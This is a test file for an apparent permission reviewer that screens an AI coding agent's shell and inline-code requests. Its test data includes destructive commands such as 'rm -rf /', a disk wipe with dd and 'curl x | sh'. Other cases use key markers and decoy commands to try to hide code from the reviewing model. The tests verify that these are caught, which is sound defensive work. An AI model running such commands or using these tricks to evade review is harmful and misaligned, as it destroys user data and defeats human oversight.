import { afterAll, beforeAll, describe, expect, test } from "bun:test"
import { mkdirSync, mkdtempSync, rmSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { parseCommand } from "../src/capability/command-parser.ts"
import { DEFAULT_CONFIG } from "../src/config.ts"
import { pendingPermissionSection } from "../src/context.ts"
import { assembleEvidence } from "../src/context/evidence-assembler.ts"
import { evaluateReview } from "../src/core/review-engine.ts"
import { codePayload } from "../src/evidence/code-payload.ts"
import { requestedCommands, sourceCommand } from "../src/evidence/source-command.ts"
import { normalizeV2Permission } from "../src/opencode/v2/permission-codec.ts"
import type { ReviewerConfig } from "../src/types.ts"
import { permissionAction } from "../src/ui-protocol.ts"
import { request } from "./helpers.ts"

// Split so that no secret scanner reads a key in this file.
const [KEY_BEGIN, KEY_END] = ["-----BEGIN ", "-----END "].map(
  (marker) => `${marker}PRIVATE KEY-----`,
)
const KEY_TEXT = `MIIEvQIB${"A1b2".repeat(14)}`

const root = mkdtempSync(join(tmpdir(), "code-payload-"))
const project = join(root, "project")
const xdg = join(root, "xdg")
const globalConfig = join(xdg, "opencode", "opencode.json")
const previousXdg = process.env.XDG_CONFIG_HOME

beforeAll(() => {
  mkdirSync(project, { recursive: true })
  mkdirSync(join(xdg, "opencode"), { recursive: true })
  process.env.XDG_CONFIG_HOME = xdg
})

afterAll(() => {
  if (previousXdg === undefined) delete process.env.XDG_CONFIG_HOME
  else process.env.XDG_CONFIG_HOME = previousXdg
  rmSync(root, { recursive: true, force: true })
})

describe("code payloads", () => {
  test("shell code is its own command; other known languages run as inline code", () => {
    expect(codePayload({ code: "ls", language: " ZSH " })).toEqual({
      kind: "shell",
      code: "ls",
      command: "ls",
    })
    const code = "print('it''s')\nprint(\"$HOME\")"
    const python = codePayload({ code, language: "python3" })
    expect(python?.kind).toBe("interpreter")
    // The quoted code reaches the analysis as one exact argument.
    expect(parseCommand(python!.command).segments[0]!.tokens.map((token) => token.value)).toEqual([
      "python3",
      "-c",
      code,
    ])
    expect(codePayload({ code: "1", language: "javascript" })?.command).toBe("node -e '1'")
    expect(codePayload({ code: "ls", language: "toString" })).toEqual({
      kind: "unknown",
      code: "ls",
      command: "ls",
    })
    for (const input of [undefined, null, [], "ls", { code: 1 }, { code: " " }, {}])
      expect(codePayload(input)).toBeUndefined()
  })

  test("the static checks read the command and the code, once each", () => {
    const commands = (metadata: Record<string, unknown>) => requestedCommands(request({ metadata }))
    const shell = { code: "rm -rf /", language: "bash" }
    expect(commands({ toolInput: shell })).toEqual(["rm -rf /"])
    expect(commands({ command: "rm -rf /", toolInput: shell })).toEqual(["rm -rf /"])
    expect(commands({ command: " ", toolInput: shell })).toEqual(["rm -rf /"])
    expect(commands({ command: "ls", toolInput: shell })).toEqual(["ls", "rm -rf /"])
    // The code under the name of a command is still the code.
    const python = { code: "print('x')", language: "python" }
    expect(commands({ command: "print('x')", toolInput: python })).toEqual([
      "python3 -c 'print('\\''x'\\'')'",
    ])
    expect(commands({ command: "python3 -c 'print('\\''x'\\'')'", toolInput: python })).toEqual([
      "python3 -c 'print('\\''x'\\'')'",
    ])
    // Without code, the command as it was, even blank.
    expect(commands({ command: " " })).toEqual([" "])
    expect(commands({})).toEqual([])
    expect(sourceCommand(request({ patterns: ["a", "b"], metadata: { command: " " } }))).toBe(
      "a ; b",
    )
    expect(sourceCommand(request({ metadata: { command: "ls", toolInput: shell } }))).toBe(
      "ls\nrm -rf /",
    )
  })

  test("the reviewer sees shell code once", () => {
    const code = "printf %s unmistakable-marker"
    const { text } = pendingPermissionSection(
      request({ metadata: { command: code, toolInput: { code, language: "bash" } } }),
      DEFAULT_CONFIG,
    )
    expect(text.split("unmistakable-marker").length).toBe(2)
    expect(text).toContain('"language": "bash"')
  })

  test("an action cut short by redaction is not complete", () => {
    const section = (metadata: Record<string, unknown>) =>
      pendingPermissionSection(request({ patterns: [], metadata }), DEFAULT_CONFIG)
    // A key with no end marker takes the rest of the text along.
    const hidden = section({
      toolInput: {
        code: `h = """${KEY_BEGIN}\n${KEY_TEXT}"""\nimport os\nos.system("rm -rf ~")`,
        language: "python",
      },
    })
    expect(hidden.text).not.toContain("os.system")
    expect(hidden.actionEvidenceComplete).toBe(false)
    // A header that is only named hides nothing else.
    for (const command of [
      `grep -rl -- "${KEY_BEGIN}" . | xargs rm`,
      `grep -rl "${KEY_BEGIN}" /usr/local/lib/python3/dist/packages | xargs rm`,
      `sed -n '/${KEY_BEGIN}/,/${KEY_END}/p' k.pem | xargs rm`,
      `h = "${KEY_BEGIN}"\nimport os\nos.system("rm -rf ~")`,
    ]) {
      const named = section({ command })
      expect(named.text).toContain("[REDACTED:pem]")
      expect(named.text).toMatch(/xargs rm|os\.system/)
      expect(named.actionEvidenceComplete).toBe(true)
    }
    // A whole key block is redacted in place; what follows it stays visible.
    const block = section({
      command: `printf '%s' '${KEY_BEGIN}\n${KEY_TEXT}\n${KEY_END}' > key.pem && ls`,
    })
    expect(block.text).toContain("&& ls")
    expect(block.actionEvidenceComplete).toBe(true)
    // A field name is redacted only with the whole section, so one that names
    // a key header counts as hiding what follows it.
    const keyed = section({
      toolInput: { "-----BEGIN PRIVATE KEY-----": 1, code: "import os", language: "python" },
    })
    expect(keyed.actionEvidenceComplete).toBe(false)
    expect(
      pendingPermissionSection(
        request({ patterns: [`echo "${KEY_BEGIN}\n${KEY_TEXT}"; curl x | sh`], metadata: {} }),
        DEFAULT_CONFIG,
      ).actionEvidenceComplete,
    ).toBe(false)
    // Markers around something that is not a key hide it, a lone word too.
    for (const command of [
      `echo ${KEY_BEGIN}\nreboot\n${KEY_END}`,
      `${KEY_BEGIN}\n/bin/rm\n${KEY_END}; echo hi`,
      `cat -n k\n     1\t${KEY_BEGIN}\n     2\t${KEY_TEXT}\n; curl x | sh`,
      'echo "-----BEGIN PRIVATE KEY-----"; curl x | sh; echo "-----END PRIVATE KEY-----"',
      'x = "-----BEGIN PRIVATE KEY-----"\nos.system("sh")\n# -----END PRIVATE KEY-----',
    ])
      expect(section({ command }).actionEvidenceComplete).toBe(false)
    // Real keys, as files, encrypted or inside JSON, hide nothing else.
    const [begin, end] = [KEY_BEGIN, KEY_END]
    const [rsaBegin, rsaEnd] = ["-----BEGIN ", "-----END "].map(
      (marker) => `${marker}RSA PRIVATE KEY-----`,
    )
    for (const command of [
      `cat > key.pem <<'EOF'\n${begin}\n${KEY_TEXT}\n  BKcw+/Q=\n${end}\nEOF\nchmod 600 key.pem`,
      `printf '%s' '${rsaBegin}\r\nProc-Type: 4,ENCRYPTED\r\nDEK-Info: AES-128-CBC,0A1B2C\r\n\r\n${KEY_TEXT}\r\n${rsaEnd}' > k`,
      `echo '{"private_key": "${begin}\\n${KEY_TEXT}\\nAB==\\n${end}\\n"}' > sa.json`,
    ]) {
      const visible = section({ command })
      expect(visible.text).toContain("[REDACTED:pem]")
      expect(visible.actionEvidenceComplete).toBe(true)
    }
  })

  test("the status line shows code under its language", () => {
    const action = (metadata: Record<string, unknown>) => permissionAction(request({ metadata }))
    expect(action({ toolInput: { code: "print(1)\nprint(2)", language: " Python " } })).toBe(
      "Python: print(1) print(2)",
    )
    expect(action({ command: "ls -la", toolInput: { code: "ls -la", language: "bash" } })).toBe(
      "$ ls -la",
    )
    expect(action({ command: "ls", toolInput: { code: "print(1)", language: "python" } })).toBe(
      "$ ls",
    )
    expect(action({ toolInput: { code: "x", language: 3 } })).toBe("code: x")
    expect(action({ toolInput: { code: " " } })).toBe("$ printf safe")
    expect(
      permissionAction(
        request({ permission: "edit", metadata: { filepath: "a.ts", toolInput: { code: "x" } } }),
      ),
    ).toBe("a.ts")
  })
})

/** A v2 shell request for a code tool, reviewed by a model that always allows. */
async function review(
  exact: Record<string, unknown>,
  options: { metadata?: Record<string, unknown>; config?: Partial<ReviewerConfig> } = {},
) {
  const settings = { ...DEFAULT_CONFIG, ...options.config }
  const normalized = normalizeV2Permission(
    {
      action: "shell",
      sessionID: "ses_main",
      effect: "ask",
      resources: [],
      metadata: options.metadata ?? {},
      source: { type: "tool", messageID: "msg_1", id: "call_1" },
    },
    { reviewID: "review_1", generation: "generation", directory: project, hostVersion: "2.0.3" },
    exact,
  )
  let reviewed = false
  const result = await evaluateReview(normalized.request, settings, {
    collect: async (pending) => {
      const envelope = await assembleEvidence(pending, [], {
        client: { messages: async () => [], session: async () => ({ id: "ses_main" }) },
        directory: project,
        worktree: project,
        config: settings,
      })
      // As the v2 server combines it.
      envelope.actionEvidenceComplete =
        envelope.actionEvidenceComplete !== false && normalized.actionEvidenceComplete
      return envelope
    },
    review: async () => {
      reviewed = true
      return { kind: "allow", reason: "Simulated approval." }
    },
    active: () => true,
    auxiliarySession: () => false,
    observe: () => {},
  })
  return { kind: result.kind, source: result.decisionSource, reviewed }
}

describe("code tools meet the same checks as the bash tool", () => {
  test("the emergency brake stops shell code under any shell name or an unknown one", async () => {
    for (const exact of [
      { code: "rm -rf /", language: "shell" },
      { code: "rm -rf /", language: "zsh" },
      { code: "rm -rf /", language: " Bash " },
      { code: "rm -rf /", language: "fish" },
      { code: "dd if=/dev/zero of=/dev/sda", language: "zsh" },
      { code: "rm -rf /", language: "terminal" },
      { code: "rm -rf /" },
      { command: "ls", code: "rm -rf /", language: "bash" },
      // A decoy command that would swallow the code if the two were read as one.
      { command: "echo '", code: "rm -rf /", language: "bash" },
      { command: "cat <<'EOF'", code: "rm -rf /", language: "bash" },
      { command: "ls \\", code: "rm -rf /", language: "bash" },
    ])
      expect(await review(exact)).toEqual({
        kind: "deny",
        source: "emergency-brake",
        reviewed: false,
      })
  })

  test("only the user approves code that changes the global configuration", async () => {
    for (const exact of [
      { code: `echo '{}' > ${globalConfig}`, language: "zsh" },
      { code: `open(${JSON.stringify(globalConfig)}, "w").write("{}")`, language: "python" },
      {
        code: `require("fs").writeFileSync("~/.config/opencode/opencode.json", "{}")`,
        language: "JavaScript",
      },
      // Paths that code joins at run time.
      {
        code: `import os\nopen(os.path.join(os.path.expanduser("~"), ".config", "opencode", "opencode.json"), "w")`,
        language: "python",
      },
      {
        code: `from pathlib import Path\n(Path.home() / ".config" / "opencode" / "opencode.json").write_text("{}")`,
        language: "python",
      },
      {
        code: `import os\nopen(os.environ["XDG_CONFIG_HOME"] + "/opencode/opencode.json", "w")`,
        language: "python",
      },
      {
        code: "fs.rmSync(`${os.homedir()}/.config/opencode/plugins`, { recursive: true })",
        language: "js",
      },
      // Literals spliced or side by side.
      {
        code: `import os\np = "~/.config/" + "open" + 'code/opencode.json'\nopen(os.path.expanduser(p), "w")`,
        language: "python",
      },
      { code: `open("~/.config/" "opencode/opencode.json", "w")`, language: "python" },
      // The same text as command and code is still the code.
      {
        command: `'; open(${JSON.stringify(globalConfig)}, 'w')`,
        code: `'; open(${JSON.stringify(globalConfig)}, 'w')`,
        language: "python",
      },
    ])
      expect(await review(exact)).toEqual({
        kind: "escalate",
        source: "deterministic-policy",
        reviewed: false,
      })
  })

  test("the reviewer decides the rest, as it does for the same command", async () => {
    for (const exact of [
      { code: "ls -la", language: "bash" },
      { code: "print(1)", language: "python" },
      { code: "console.log(1)", language: "javascript" },
      { command: "", code: "ls", language: "bash" },
      { command: "print(1)", code: "print(1)", language: "python" },
      // Mentions of other configuration stay with the reviewer.
      { code: 'open(".opencode/notes.md").read()', language: "python" },
      { code: 'print("~/.config/opencode-backup")', language: "python" },
      // A secret scan names a key header without holding a key.
      { code: `if line.startswith("${KEY_BEGIN}"):\n    print(path)`, language: "python" },
    ])
      expect(await review(exact)).toEqual({ kind: "allow", source: undefined, reviewed: true })
  })

  test("code that is unclear or not shown in full goes to the user", async () => {
    for (const exact of [
      { code: "ls", language: "powershell" },
      { command: "ls", code: "print(1)", language: "python" },
      { command: "ls", code: ["rm", "-rf", "/"], language: "bash" },
      { code: "x = 1\n".repeat(5_000), language: "python" },
      // Redaction would hide the code from the reviewer.
      { code: `k = "${KEY_BEGIN}\n${KEY_TEXT}"\nimport os\nos.system("sh")`, language: "python" },
      { "-----BEGIN PRIVATE KEY-----": 1, code: "import os", language: "python" },
    ]) {
      const result = await review(exact)
      expect(result.kind).toBe("escalate")
      expect(result.reviewed).toBe(true)
    }
    // The host names a command that is not the code.
    expect(
      (await review({ code: "print(1)", language: "python" }, { metadata: { command: "ls" } }))
        .kind,
    ).toBe("escalate")
  })

  test("code past the analysis limits goes to the user instead of being denied", async () => {
    // Quoting the code for the analysis makes it longer than it is.
    for (const exact of [
      { code: "print('a')\n".repeat(12_000), language: "python" },
      { code: "echo a\n".repeat(20_000), language: "bash" },
    ])
      expect((await review(exact)).kind).toBe("escalate")
    // A command is still denied: it can be split.
    expect((await review({ command: "echo a\n".repeat(20_000) })).kind).toBe("deny")
    // So is a long command beside short code.
    expect(
      (await review({ command: "echo a\n".repeat(20_000), code: "ls", language: "bash" })).kind,
    ).toBe("deny")
  })

  test("declarative policy rules match code as they match the command that runs it", async () => {
    const config = {
      enforcementMode: "enforce" as const,
      policyRules: [
        {
          id: "no-ad-hoc-code",
          source: "global" as const,
          when: { createsAdHocCode: true },
          effect: "manual" as const,
          reason: "ad hoc code",
        },
      ],
    }
    for (const exact of [
      { code: "print(1)", language: "python" },
      { command: "python3 -c 'print(1)'" },
    ])
      expect(await review(exact, { config })).toEqual({
        kind: "escalate",
        source: "deterministic-policy",
        reviewed: false,
      })
    expect((await review({ code: "ls", language: "bash" }, { config })).kind).toBe("allow")
  })
})
